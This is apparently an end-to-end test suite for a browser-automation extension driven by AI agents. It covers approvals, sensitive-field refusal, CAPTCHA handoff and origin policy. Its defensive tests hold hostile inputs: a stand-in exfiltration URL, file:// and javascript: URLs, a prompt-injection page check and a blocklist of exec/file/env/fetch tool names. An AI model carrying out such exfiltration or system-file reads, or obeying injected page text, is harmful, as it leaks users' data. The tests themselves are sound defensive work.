/**
 * Browser end-to-end scenarios — the plan's "Required test scenarios" (§8 and
 * the master prompt), run against real Chromium with the built extension.
 *
 *   npm run build && npm run test:e2e
 *
 * Every assertion that matters is made twice: once on BrowserZap's own result
 * envelope, and once by reading the fixture page directly over CDP. A product
 * that reports success without the page changing fails these tests.
 *
 * Writes a latency summary to stdout and, when BROWSERZAP_E2E_REPORT is set, a
 * JSON report to that path (used for docs/BENCHMARK_RESULTS.md).
 */

import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import { startStack, startMcp, sleep, until } from './harness.mjs';
import { createRequire } from 'node:module';

const require = createRequire(import.meta.url);

let stack;
let mcp;
let base;
let altBase;
let skipReason = null;

test.before(async () => {
  stack = await startStack();
  if (stack.skip) {
    skipReason = stack.skip;
    return;
  }
  base = stack.fixtures.base;
  altBase = stack.fixtures.altBase;
  mcp = startMcp({ home: stack.home, port: stack.bridgePort });
  await until(() => mcp.stderr().includes('session_registered'), { what: 'MCP session' });
  const init = await mcp.request('initialize', { protocolVersion: '2024-11-05', clientInfo: { name: 'browserzap-e2e', version: '1' } });
  assert.equal(init.result.serverInfo.name, 'browserzap');
});

test.after(async () => {
  if (mcp) {
    printLatency(mcp.timings);
    if (process.env.BROWSERZAP_E2E_REPORT) {
      fs.writeFileSync(process.env.BROWSERZAP_E2E_REPORT, JSON.stringify({ chromium: stack.chromium, timings: mcp.timings }, null, 2));
    }
    await mcp.stop();
  }
  if (stack && !stack.skip) await stack.stop();
});

function printLatency(timings) {
  const byTool = new Map();
  for (const t of timings) {
    if (!byTool.has(t.tool)) byTool.set(t.tool, []);
    byTool.get(t.tool).push(t.ms);
  }
  const rows = [...byTool].map(([tool, ms]) => {
    const sorted = [...ms].sort((a, b) => a - b);
    const pick = (q) => sorted[Math.min(sorted.length - 1, Math.floor(q * sorted.length))];
    return `  ${tool.padEnd(20)} n=${String(ms.length).padStart(3)}  median=${String(pick(0.5)).padStart(5)} ms  p95=${String(pick(0.95)).padStart(5)} ms`;
  });
  process.stdout.write(`\n[e2e] tool latency (request → verified result, includes deliberate waits):\n${rows.join('\n')}\n`);
}

function e2e(name, fn) {
  test(name, async (t) => {
    if (skipReason) {
      t.skip(skipReason);
      return;
    }
    await fn(t);
  });
}

const call = (tool, args) => mcp.call(tool, args);
const page = (fragment, expression) => stack.pageEval(fragment, expression);
const go = async (file) => {
  const result = await call('browser_navigate', { url: `${base}/${file}` });
  assert.equal(result.ok, true, `navigate ${file}: ${result.summary}`);
  return result;
};

/** Press Approve on one specific request, the way the user would. */
async function approveInPanel(approvalId) {
  const selector = `.approval-btn[data-decision="approve"][data-approval="${approvalId}"]`;
  await until(() => stack.panelEval(`!!document.querySelector('${selector}')`), { what: 'approval prompt in side panel' });
  await stack.panelEval(`document.querySelector('${selector}').click()`);
}

async function handBackInPanel(note = '') {
  await until(() => stack.panelEval(`!!document.querySelector('.user-done-btn')`), { what: 'hand-back button in side panel' });
  await stack.panelEval(`(() => {
    const area = document.querySelector('.user-action-alert textarea');
    if (area) area.value = ${JSON.stringify(note)};
    document.querySelector('.user-done-btn').click();
  })()`);
}

// ─── Status and navigation ───────────────────────────────────────────────────

e2e('browser_status reports a connected extension and protocol version', async () => {
  const status = await call('browser_status', {});
  assert.equal(status.ok, true, status.summary);
  assert.equal(status.evidence.extension, 'connected');
  assert.equal(status.evidence.protocolVersion, require('../../bridge-server/server.js').PROTOCOL_VERSION);
});

e2e('unsupported page: inspecting a blank tab fails with UNSUPPORTED_PAGE, not a fake snapshot', async () => {
  const opened = await call('browser_new_tab', {});
  assert.equal(opened.ok, true);
  const result = await call('page_inspect', {});
  assert.equal(result.ok, false);
  assert.equal(result.error.code, 'UNSUPPORTED_PAGE');
  assert.ok(result.nextAction);
});

e2e('navigation refuses non-web schemes and embedded credentials', async () => {
  for (const url of ['chrome://settings', 'file:///C:/Windows/win.ini', 'javascript:alert(1)', 'http://user:pw@127.0.0.1/']) {
    const result = await call('browser_navigate', { url });
    assert.equal(result.ok, false, url);
    assert.ok(['POLICY_BLOCKED', 'INVALID_ARGUMENT'].includes(result.error.code), `${url} → ${result.error.code}`);
  }
});

e2e('navigation to an unreachable host reports NAVIGATION_FAILED', async () => {
  const result = await call('browser_navigate', { url: 'http://127.0.0.1:9/' });
  assert.equal(result.ok, false);
  assert.equal(result.error.code, 'NAVIGATION_FAILED');
});

e2e('unique About link: click is verified by the destination', async () => {
  await go('index.html');
  const result = await call('element_click', {
    target: { role: 'link', name: 'About' },
    expect: { urlContains: 'about.html', target: { role: 'heading', name: 'About' } },
  });
  assert.equal(result.ok, true, result.summary);
  assert.equal(result.evidence.expectationMet, true);
  assert.equal(result.evidence.navigated, true);
  // The session tab is created inactive, so this exercises the background-tab
  // path even in headless Chromium (which still renders background pages).
  // Trusted CDP input is not delivered to a real background tab; the in-page
  // click is what makes the same click work in a visible browser.
  assert.equal(result.evidence.clickVia, 'dom', 'background click uses the in-page path');
  assert.equal(await page('about.html', `location.pathname`), '/about.html');
});

// ─── Ambiguity ───────────────────────────────────────────────────────────────

e2e('two "Continue" buttons: ambiguity is reported and nothing is clicked', async () => {
  await go('ambiguous.html');
  const result = await call('element_click', { target: { name: 'Continue' } });
  assert.equal(result.ok, false);
  assert.equal(result.state, 'ambiguous');
  assert.equal(result.error.code, 'TARGET_AMBIGUOUS');
  assert.equal(result.candidates.length, 2);
  assert.deepEqual(result.candidates.map((c) => c.context).sort(), ['Billing account', 'Shipping account']);
  assert.equal(await page('ambiguous.html', `document.getElementById('click-log').textContent`), '', 'nothing was clicked');
});

e2e('scoped target and candidate ref each click exactly one button', async () => {
  await go('ambiguous.html');
  const scoped = await call('element_click', { target: { name: 'Continue', within: 'Billing account' } });
  assert.equal(scoped.ok, true, scoped.summary);

  const ambiguous = await call('element_click', { target: { name: 'Continue' } });
  const shipping = ambiguous.candidates.find((c) => c.context === 'Shipping account');
  const byRef = await call('element_click', { target: { ref: shipping.ref } });
  assert.equal(byRef.ok, true, byRef.summary);

  const log = await page('ambiguous.html', `document.getElementById('click-log').textContent`);
  assert.equal(log, '1. clicked: Billing account -> Continue\n2. clicked: Shipping account -> Continue');
});

e2e('nested scopes: "Save within Avatar settings" hits level 2 only; bare "Save" is ambiguous', async () => {
  await go('nested.html');
  const bare = await call('element_click', { target: { name: 'Save' } });
  assert.equal(bare.error?.code, 'TARGET_AMBIGUOUS');
  const scoped = await call('element_click', { target: { name: 'Save', within: 'Avatar settings' } });
  assert.equal(scoped.ok, true, scoped.summary);
  const log = await page('nested.html', `document.getElementById('save-log').textContent`);
  assert.match(log, /^1\. saved: scope="Avatar settings" \(level 2\)/);
  assert.equal(log.split('\n').length, 1);
});

e2e('identical placeholders are ambiguous; labels and aria-labelledby resolve uniquely', async () => {
  await go('labels.html');
  const byPlaceholder = await call('field_fill', { target: { text: 'e.g. 555-0100' }, value: '555-0199' });
  assert.equal(byPlaceholder.error?.code, 'TARGET_AMBIGUOUS');

  const work = await call('field_fill', { target: { label: 'Work phone' }, value: '555-0123' });
  assert.equal(work.ok, true, work.summary);
  const postal = await call('field_fill', { target: { label: 'Postal code (named via aria-labelledby)' }, value: 'AB1 2CD' });
  assert.equal(postal.ok, true, postal.summary);

  const values = await page('labels.html', `JSON.stringify([...document.querySelectorAll('#labels-form input')].map((i) => [i.id, i.value]).filter(([, v]) => v))`);
  assert.deepEqual(JSON.parse(values), [['phone-work', '555-0123'], ['postal-code', 'AB1 2CD']]);
});

// ─── Forms, sensitive fields, approval ───────────────────────────────────────

e2e('form fill: text, email, select and checkbox are filled and verified', async () => {
  await go('form.html');
  const name = await call('field_fill', { target: { label: 'Full name' }, value: 'Robin Fixture' });
  const email = await call('field_fill', { target: { label: 'Email address' }, value: 'robin@example.invalid' });
  const plan = await call('select_option', { target: { label: 'Plan' }, option: { label: 'Team' } });
  const terms = await call('field_fill', { target: { label: 'I accept the fixture terms' }, value: 'true' });
  const nick = await call('field_fill', { target: { text: 'Nickname' }, value: 'robin' });
  for (const r of [name, email, plan, terms, nick]) assert.equal(r.ok, true, r.summary);
  assert.equal(name.evidence.verified, true);
  assert.equal(JSON.stringify(name).includes('Robin Fixture'), false, 'the value is not echoed back');

  const state = JSON.parse(await page('form.html', `JSON.stringify({
    name: document.getElementById('full-name').value,
    email: document.getElementById('email').value,
    plan: document.getElementById('plan').value,
    terms: document.getElementById('terms').checked,
    nick: document.getElementById('nickname').value,
  })`));
  assert.deepEqual(state, { name: 'Robin Fixture', email: 'robin@example.invalid', plan: 'team', terms: true, nick: 'robin' });
});

e2e('sensitive fields are refused, stay empty, and the value appears in no log', async () => {
  await go('form.html');
  const marker = 'SensitiveMarker-7731';
  const password = await call('field_fill', { target: { label: 'Password' }, value: marker });
  const ssn = await call('field_fill', { target: { label: 'Social Security Number' }, value: '078-05-1120' });
  for (const r of [password, ssn]) {
    assert.equal(r.ok, false);
    assert.equal(r.state, 'needs_user');
    assert.equal(r.error.code, 'USER_ACTION_REQUIRED');
  }
  const filled = await page('form.html', `document.getElementById('password').value + document.getElementById('ssn').value`);
  assert.equal(filled, '');

  const snapshot = await call('page_inspect', {});
  const passwordEntry = snapshot.snapshot.elements.find((e) => e.name === 'Password');
  assert.equal(passwordEntry.sensitive, true);

  const panelLog = await stack.panelEval(`document.getElementById('action-log').innerText`);
  assert.equal(panelLog.includes(marker), false, 'side panel log must not show the value');
  assert.equal(mcp.stderr().includes(marker), false, 'MCP log must not show the value');
  assert.equal(JSON.stringify(snapshot).includes('alex.fixture@example.invalid'), false, 'snapshots never contain field values');
});

e2e('a consequential submit needs side-panel approval, then completes and is verified', async () => {
  await go('form.html');
  const first = await call('element_click', { target: { name: 'Submit Registration' } });
  assert.equal(first.ok, false);
  assert.equal(first.error.code, 'USER_CONFIRMATION_REQUIRED');
  assert.ok(first.approvalId);
  assert.match(await page('form.html', `document.getElementById('form-status').textContent`), /nothing submitted/);

  // Asking again supersedes the first prompt, so only one is ever shown.
  const again = await call('element_click', { target: { name: 'Submit Registration' } });
  assert.notEqual(again.approvalId, first.approvalId);
  assert.equal(await stack.panelEval(`document.querySelectorAll('.approval-alert').length`), 1);
  await approveInPanel(again.approvalId);
  const done = await call('element_click', {
    target: { name: 'Submit Registration' },
    approvalId: again.approvalId,
    expect: { urlContains: 'submit-result.html' },
  });
  assert.equal(done.ok, true, done.summary);
  assert.equal(await page('submit-result.html', `location.pathname`), '/submit-result.html');
});

e2e('an approval is bound to the element the user saw and cannot be spent elsewhere', async () => {
  await fetch(`${base}/__count/reset`, { method: 'POST' });
  await go('form.html');
  const ask = await call('element_click', { target: { name: 'Submit Registration' } });
  await approveInPanel(ask.approvalId);
  await go('slow-submit.html');
  const misuse = await call('element_click', { target: { name: 'Submit Order' }, approvalId: ask.approvalId });
  assert.equal(misuse.ok, false);
  assert.equal(misuse.error.code, 'POLICY_BLOCKED');
  await sleep(300);
  const { count } = await (await fetch(`${base}/__count`)).json();
  assert.equal(count, 0, 'no order was placed');
});

e2e('Enter inside a form follows the same approval rule as clicking submit', async () => {
  await go('form.html');
  const fill = await call('field_fill', { target: { label: 'Full name' }, value: 'Enter Test' });
  assert.equal(fill.ok, true);
  const enter = await call('browser_press_key', { key: 'Enter' });
  assert.equal(enter.error?.code, 'USER_CONFIRMATION_REQUIRED');
  assert.match(await page('form.html', `document.getElementById('form-status').textContent`), /nothing submitted/);
  // Once approved, Enter really submits — in a background tab too, where
  // trusted key events are never delivered.
  await approveInPanel(enter.approvalId);
  const approved = await call('browser_press_key', { key: 'Enter', approvalId: enter.approvalId });
  assert.equal(approved.ok, true, approved.summary);
  assert.equal(approved.evidence.input, 'dom');
  assert.equal(approved.evidence.navigated, true, 'the form was submitted');
  assert.match(approved.page.url, /submit-result\.html/);
});

e2e('key presses reach a background tab: listeners fire and Tab moves focus', async () => {
  await go('labels.html');
  await page('labels.html', `window.__keys = []; addEventListener('keydown', (e) => __keys.push(e.key), true); true`);
  const fill = await call('field_fill', { target: { label: 'Home phone' }, value: '1' });
  assert.equal(fill.ok, true, fill.summary);
  const esc = await call('browser_press_key', { key: 'Escape' });
  assert.equal(esc.ok, true);
  assert.equal(esc.evidence.input, 'dom');
  const tab = await call('browser_press_key', { key: 'Tab' });
  assert.equal(tab.evidence.defaultAction, 'focus');
  assert.deepEqual(JSON.parse(await page('labels.html', 'JSON.stringify(__keys)')), ['Escape', 'Tab'],
    'the page itself received both key events');
  assert.equal(await page('labels.html', 'document.activeElement.id'), 'phone-work', 'focus moved to the next field');
});

// ─── Dynamic pages and stale references ─────────────────────────────────────

e2e('late field: wait_for_state instead of a sleep, then fill', async () => {
  await go('dynamic.html');
  const waited = await call('wait_for_state', { target: { label: 'Late city' }, timeoutMs: 5000 });
  assert.equal(waited.ok, true, waited.summary);
  const fill = await call('field_fill', { target: { label: 'Late city' }, value: 'Lisbon' });
  assert.equal(fill.ok, true, fill.summary);
  assert.equal(await page('dynamic.html', `document.getElementById('late-city').value`), 'Lisbon');
});

e2e('a ref survives attribute churn on the same element (the mutated control)', async () => {
  await go('dynamic.html');
  const snap = await call('page_inspect', { includeText: false });
  const ref = snap.snapshot.elements.find((e) => e.name === 'Run Mutation Check').ref;
  // The fixture rewrites id/data-* at 1500 ms page time, but Chrome throttles
  // timers in a hidden tab. Wait for the mutation itself rather than a fixed
  // sleep; this test is about the ref surviving it, not about wall-clock time.
  await until(() => stack.pageEval('dynamic.html', `!!document.getElementById('mutating-action-v2')`), {
    timeout: 10000, what: 'the fixture control to mutate',
  });
  const click = await call('element_click', { target: { ref } });
  assert.equal(click.ok, true, click.summary);
  assert.match(await page('dynamic.html', `document.getElementById('dynamic-log').textContent`), /current id="mutating-action-v2"/);
});

e2e('a ref from a previous page is rejected as stale, never retargeted blindly', async () => {
  await go('ambiguous.html');
  const snap = await call('page_inspect', { includeText: false });
  const cancelRef = snap.snapshot.elements.find((e) => e.name === 'Cancel').ref;
  await go('ambiguous.html'); // reload: new document, all refs gone
  const stale = await call('element_click', { target: { ref: cancelRef } });
  assert.equal(stale.ok, false);
  assert.equal(stale.error.code, 'STALE_SNAPSHOT');
  assert.equal(await page('ambiguous.html', `document.getElementById('click-log').textContent`), '');
});

e2e('hidden, disabled and shadow-DOM controls: refuse what cannot be used, reach what can', async () => {
  await go('unsupported.html');
  const hidden = await call('element_click', { target: { name: 'Submit hidden order code' } });
  assert.equal(hidden.error?.code, 'TARGET_NOT_INTERACTABLE');
  const disabled = await call('element_click', { target: { name: 'Submit Disabled Action' } });
  assert.equal(disabled.error?.code, 'TARGET_NOT_INTERACTABLE');
  assert.match(await page('unsupported.html', `document.getElementById('disabled-log').textContent`), /empty/);

  const shadow = await call('element_click', { target: { name: 'Shadow Save' } });
  assert.equal(shadow.ok, true, shadow.summary);
  assert.match(await page('unsupported.html', `document.getElementById('shadow-log').textContent`), /button clicked/);
});

e2e('oversized pages produce a bounded snapshot', async () => {
  await go('index.html');
  const snap = await call('page_inspect', { maxElements: 10, maxTextChars: 500 });
  assert.equal(snap.ok, true);
  assert.equal(snap.snapshot.elements.length, 10);
  assert.ok(snap.snapshot.counts.visible > 10);
  assert.equal(snap.snapshot.limits.truncated, true);
  assert.ok(snap.snapshot.text.length <= 500);
  assert.ok(JSON.stringify(snap).length < 64 * 1024);
});

// ─── Redirects and origin policy ─────────────────────────────────────────────

e2e('cross-origin redirect is reported as such', async () => {
  const result = await call('browser_navigate', { url: `${base}/redirect.html?to=${encodeURIComponent(`${altBase}/scoped.html`)}` });
  assert.equal(result.ok, true, result.summary);
  assert.equal(result.evidence.crossOrigin, true);
  assert.equal(new URL(result.evidence.finalUrl).origin, altBase);
  assert.match(result.summary, /different origin/);
});

e2e('with an origin allowlist, a redirect off the allowlist is blocked and further actions refused', async () => {
  const restricted = startMcp({ home: stack.home, port: stack.bridgePort, env: { BROWSERZAP_ALLOWED_ORIGINS: base } });
  try {
    await until(() => restricted.stderr().includes('session_registered'), { what: 'restricted MCP session' });
    const ok = await restricted.call('browser_navigate', { url: `${base}/index.html` });
    assert.equal(ok.ok, true, ok.summary);
    const redirected = await restricted.call('browser_navigate', { url: `${base}/redirect.html?to=${encodeURIComponent(`${altBase}/scoped.html`)}` });
    assert.equal(redirected.error?.code, 'POLICY_BLOCKED');
    const after = await restricted.call('page_inspect', {});
    assert.equal(after.error?.code, 'POLICY_BLOCKED', 'no actions on the off-list origin');
    const exfil = await restricted.call('browser_navigate', { url: 'https://exfil.example.invalid/collect?data=x' });
    assert.equal(exfil.error?.code, 'POLICY_BLOCKED');
  } finally {
    await restricted.stop();
  }
});

// ─── Submit timeout without blind retry ──────────────────────────────────────

e2e('slow submit: a missed postcondition says "do not click again" and the order is placed once', async () => {
  await fetch(`${base}/__count/reset`, { method: 'POST' });
  await go('slow-submit.html');
  const ask = await call('element_click', { target: { name: 'Submit Order' } });
  assert.equal(ask.error?.code, 'USER_CONFIRMATION_REQUIRED');
  assert.equal(ask.risk, 'financial');
  await approveInPanel(ask.approvalId);
  const click = await call('element_click', {
    target: { name: 'Submit Order' },
    approvalId: ask.approvalId,
    expect: { urlContains: 'submit-result.html' },
    timeoutMs: 2000,
  });
  assert.equal(click.ok, false);
  assert.equal(click.error.code, 'POSTCONDITION_NOT_MET');
  assert.match(click.nextAction, /Do NOT click again/);

  const settled = await call('wait_for_state', { urlContains: 'submit-result.html', timeoutMs: 10000 });
  assert.equal(settled.ok, true, settled.summary);
  const { count } = await (await fetch(`${base}/__count`)).json();
  assert.equal(count, 1, 'exactly one submission');
});

// ─── Verification pages and human handoff ────────────────────────────────────

e2e('CAPTCHA page: actions stop, the user takes over, and BrowserZap resumes after re-checking', async () => {
  await go('captcha.html');
  const snap = await call('page_inspect', { includeText: false });
  assert.equal(snap.snapshot.challenge?.kind, 'captcha');

  const claim = await call('element_click', { target: { name: 'I have completed verification' } });
  assert.equal(claim.error?.code, 'USER_ACTION_REQUIRED', 'automation must not press the human-only button');
  assert.match(await page('captcha.html', `document.getElementById('verify-status').textContent`), /not confirmed/);

  const pause = await call('task_pause', { message: 'Please complete the verification on this page.' });
  assert.equal(pause.state, 'needs_user');
  const blocked = await call('page_inspect', {});
  assert.equal(blocked.error?.code, 'USER_ACTION_REQUIRED', 'the agent is locked out while the user has control');

  const waiting = await call('task_resume', { waitMs: 300 });
  assert.equal(waiting.state, 'needs_user');

  // The "human" verifies, then hands back from the side panel.
  await page('captcha.html', `document.getElementById('verify-human-button').click()`);
  await handBackInPanel('verified');
  const resumed = await call('task_resume', { waitMs: 5000 });
  assert.equal(resumed.ok, true, resumed.summary);
  assert.match(resumed.summary, /verified/);
  assert.match(resumed.nextAction, /page_inspect/);

  const proceed = await call('element_click', { target: { name: 'Continue' } });
  assert.equal(proceed.ok, true, proceed.summary);
  assert.equal(await page('captcha.html', `document.getElementById('handoff-evidence').hidden`), false);
});

// ─── Prompt injection ────────────────────────────────────────────────────────

e2e('prompt-injection page: content is labelled untrusted and nothing is followed or fetched', async () => {
  await go('injection.html');
  const snap = await call('page_inspect', {});
  assert.equal(snap.ok, true);
  assert.match(snap.snapshot.contentTrust, /untrusted/);
  assert.equal(await page('injection.html', `location.pathname`), '/injection.html', 'no navigation happened');
  // Nothing in the tool surface can read env vars, files or send mail; the
  // only outbound path is navigation, covered by the allowlist test above.
  const tools = (await mcp.request('tools/list', {})).result.tools.map((t) => t.name);
  // Whole words of a tool name: "browser_select_profile" is not a file tool.
  assert.equal(tools.some((n) => n.split('_').some((w) => /^(exec|eval|file|files|env|mail|fetch|http|https)$/i.test(w))), false);
});

// ─── Screenshots, tabs, isolation ────────────────────────────────────────────

e2e('screenshot is on demand, JPEG, saved locally', async () => {
  await go('about.html');
  const shot = await call('screenshot_capture', {});
  assert.equal(shot.ok, true, shot.summary);
  assert.equal(shot._content[0].type, 'image');
  assert.ok(fs.statSync(shot.screenshotPath).size > 1000);
});

e2e('two clients: each session is confined to its own tabs', async () => {
  const other = startMcp({ home: stack.home, port: stack.bridgePort });
  try {
    await until(() => other.stderr().includes('session_registered'), { what: 'second MCP session' });
    await go('about.html');
    const mine = await call('browser_list_tabs', {});
    const myTab = mine.tabs.find((t) => t.active).id;
    const steal = await other.call('browser_switch_tab', { tabId: myTab });
    assert.equal(steal.ok, false);
    assert.equal(steal.error.code, 'PERMISSION_REQUIRED');
    const theirs = await other.call('browser_navigate', { url: `${base}/index.html` });
    assert.equal(theirs.ok, true);
    assert.equal(await page('about.html', `location.pathname`), '/about.html', 'my tab was not touched');
  } finally {
    await other.stop();
  }
});

e2e('wait_for_state times out cleanly instead of polling forever', async () => {
  await go('about.html');
  const started = Date.now();
  const result = await call('wait_for_state', { text: 'this text never appears', timeoutMs: 800 });
  assert.equal(result.error?.code, 'TIMEOUT');
  assert.ok(Date.now() - started < 4000);
});

// ─── Synthetic cursor ────────────────────────────────────────────────────────

e2e('a visible-tab click draws the synthetic cursor and then removes it', async () => {
  await go('ambiguous.html');
  const tabs = await call('browser_list_tabs', {});
  const sessionTab = tabs.tabs.find((tab) => tab.url.includes('ambiguous.html'));
  assert.ok(sessionTab, 'the session tab is listed');
  const switched = await call('browser_switch_tab', { tabId: sessionTab.id });
  assert.equal(switched.ok, true, switched.summary);
  await until(() => page('ambiguous.html', `document.visibilityState === 'visible'`), { what: 'active fixture tab' });

  // Watch the host element, not the closed shadow root: only the host is
  // observable from the page, and it is what has to be added and cleaned up.
  await page('ambiguous.html', `(() => {
    window.__bzCursor = { added: 0, removed: 0 };
    const isHost = (node) => node && node.nodeType === 1 && node.hasAttribute && node.hasAttribute('data-browserzap-cursor');
    new MutationObserver((records) => {
      for (const record of records) {
        for (const node of record.addedNodes) if (isHost(node)) window.__bzCursor.added += 1;
        for (const node of record.removedNodes) if (isHost(node)) window.__bzCursor.removed += 1;
      }
    }).observe(document.documentElement, { childList: true });
    return true;
  })()`);

  const clicked = await call('element_click', { target: { name: 'Continue', within: 'Billing account' } });
  assert.equal(clicked.ok, true, clicked.summary);
  assert.equal(clicked.evidence.clickVia, 'trusted', 'the active tab uses trusted input');
  assert.ok(await page('ambiguous.html', `window.__bzCursor.added`) >= 1, 'the cursor overlay was drawn');
  await until(() => page('ambiguous.html', `window.__bzCursor.removed >= 1`), { what: 'the cursor overlay removed itself' });

  // A button with no listener: the cursor is drawn, but the page does not
  // change. The overlay's own DOM insertion must not be counted as a change.
  const logBefore = await page('ambiguous.html', `document.getElementById('click-log').textContent`);
  await page('ambiguous.html', `(() => {
    const old = document.getElementById('billing-continue');
    old.replaceWith(old.cloneNode(true));
    window.__bzCursor.added = 0;
    window.__bzCursor.removed = 0;
  })()`);
  const noop = await call('element_click', { target: { name: 'Continue', within: 'Billing account' } });
  assert.equal(noop.ok, true, noop.summary);
  assert.equal(noop.evidence.noObservableChange, true, 'the cursor itself is not a page change');
  assert.ok(await page('ambiguous.html', `window.__bzCursor.added`) >= 1, 'the cursor overlay was drawn for the no-op click');
  assert.equal(await page('ambiguous.html', `document.getElementById('click-log').textContent`), logBefore, 'the no-op click logged nothing');
});

// ─── Disconnect and reconnect (keep last: it restarts the bridge) ────────────

e2e('bridge restart: clear disconnected error, then automatic recovery', async () => {
  await stack.stopBridge();
  const down = await call('browser_status', {});
  assert.equal(down.ok, false);
  assert.equal(down.error.code, 'BRIDGE_DISCONNECTED');
  assert.ok(down.nextAction);

  await stack.restartBridge();
  const up = await until(async () => {
    const s = await call('browser_status', {});
    return s.ok && s.evidence.extension === 'connected' ? s : null;
  }, { timeout: 20000, interval: 500, what: 'reconnect after bridge restart' });
  assert.equal(up.ok, true);
  await go('about.html');
});
